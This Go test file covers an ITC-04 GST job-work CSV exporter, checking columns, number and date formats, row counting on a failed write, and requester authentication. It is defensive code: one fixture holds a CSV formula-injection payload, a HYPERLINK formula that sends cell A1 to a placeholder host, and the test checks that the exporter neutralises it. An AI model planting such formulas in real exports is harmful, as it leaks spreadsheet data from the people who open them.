package exportfiles

import (
	"context"
	"encoding/csv"
	"errors"
	"net/url"
	"strings"
	"testing"
	"time"

	"github.com/google/uuid"
	"github.com/stretchr/testify/require"

	"github.com/leadkart/leadkart-go/internal/common/authn"
	"github.com/leadkart/leadkart-go/internal/common/gsttax"
	"github.com/leadkart/leadkart-go/internal/common/tablehttp"
	"github.com/leadkart/leadkart-go/internal/common/tenancy"
	"github.com/leadkart/leadkart-go/internal/identity/app/jwt"
	"github.com/leadkart/leadkart-go/internal/purchase/app/query"
	"github.com/leadkart/leadkart-go/internal/purchase/domain/company"
)

type itc04Rows struct{ query.JobWorkReader }

func (itc04Rows) Itc04(_ context.Context, _ tenancy.ID, from, to time.Time, _ int) (query.Itc04, error) {
	return query.Itc04{From: from, To: to}, nil
}

type gstCompany struct{}

func (gstCompany) CompanyGST(context.Context, tenancy.ID) (company.GST, error) {
	return company.GST{ID: "c-1", Name: "Acme", StateCode: "29"}, nil
}

func itc04Ctx(t *testing.T) context.Context {
	t.Helper()
	tid := uuid.NewString()
	return tenancy.WithID(authn.WithClaims(t.Context(), &jwt.Claims{MembershipID: uuid.NewString(), TenantID: tid}), tenancy.ID(tid))
}

func day(t *testing.T, s string) time.Time {
	t.Helper()
	d, err := time.Parse(time.DateOnly, s)
	require.NoError(t, err)
	return d
}

// PUR-I9 / PUR-I10: each ITC-04 table is its own file in the offline tool's columns, values in rupees
// with two decimals, dates as dd-mm-yyyy, and no cell can run as a formula.
func TestWriteItc04CSV_OfficialShapeAndSafeCells(t *testing.T) {
	t.Parallel()
	d := query.Itc04{
		Sent: []query.Itc04Sent{{ChallanNo: "JW-0001", ChallanDate: day(t, "2026-11-30"), StateCode: "27", JobWorker: "x",
			Description: `=HYPERLINK("http://x/?"&A1,"open")`, UQC: "NOS", Qty: 400, ValuePaise: 8000050, GoodsType: "inputs",
			Rates: gsttax.Rates{CGSTBps: 600, SGSTBps: 600}}},
		Received: []query.Itc04Received{{GSTIN: "29AAACP1234C1Z5", StateCode: "29", ChallanNo: "JW-0001", ChallanDate: day(t, "2026-11-30"),
			ReceiptRef: "@JWC-9", JobWorkerChallanDate: day(t, "2026-12-02"), NatureOfJobWork: "packing", Description: "Carton", UQC: "NOS",
			QtyReturned: 30, QtyConsumed: 350, QtyLost: 5}},
	}

	var out strings.Builder
	n, err := writeItc04CSV(&out, d, ITC04Table4)
	require.NoError(t, err)
	require.Equal(t, 1, n)
	rows, err := csv.NewReader(strings.NewReader(out.String())).ReadAll()
	require.NoError(t, err)
	require.Equal(t, itc04Table4Header, rows[0])
	require.Equal(t, []string{"", "27", "JW-0001", "30-11-2026", "Inputs", `'=HYPERLINK("http://x/?"&A1,"open")`, "NOS", "400",
		"80000.50", "0", "6", "6", "0"}, rows[1], "an unregistered job worker carries its state; the formula is neutralised")

	out.Reset()
	n, err = writeItc04CSV(&out, d, ITC04Table5A)
	require.NoError(t, err)
	require.Equal(t, 1, n)
	rows, err = csv.NewReader(strings.NewReader(out.String())).ReadAll()
	require.NoError(t, err)
	require.Equal(t, itc04Table5AHeader, rows[0])
	require.Equal(t, []string{"29AAACP1234C1Z5", "", "JW-0001", "30-11-2026", "'@JWC-9", "02-12-2026", "packing", "Carton", "NOS",
		"380", "NOS", "5"}, rows[1])
}

type brokenPipe struct{}

func (brokenPipe) Write([]byte) (int, error) { return 0, errors.New("broken pipe") }

// The audit counts the rows handed to the file, also when the last flush fails.
func TestWriteItc04CSV_AFailedFlushStillCountsTheRows(t *testing.T) {
	t.Parallel()
	n, err := writeItc04CSV(brokenPipe{}, query.Itc04{Sent: []query.Itc04Sent{{ChallanNo: "JW-0001"}}}, ITC04Table4)
	require.Error(t, err)
	require.Equal(t, 1, n)
}

func TestITC04_WritesTheAskedTableAsTheRequester(t *testing.T) {
	t.Parallel()
	b := ITC04(query.NewItc04Handler(itc04Rows{}, gstCompany{}))
	q := url.Values{"from": {"2026-10-01"}, "to": {"2026-12-31"}, "table": {"4"}}
	var out strings.Builder

	got, err := b.Build(itc04Ctx(t), tablehttp.FormatCSV, q, &out)

	require.NoError(t, err)
	require.Equal(t, "text/csv; charset=utf-8", got.ContentType)
	require.Equal(t, "itc-04-table-4-2026-10-01-to-2026-12-31.csv", got.FileName)
	require.True(t, strings.HasPrefix(out.String(), itc04Table4Header[0]+","), out.String())
	_, err = b.Build(t.Context(), tablehttp.FormatCSV, q, &out)
	require.Error(t, err, "no requester, no file")
}
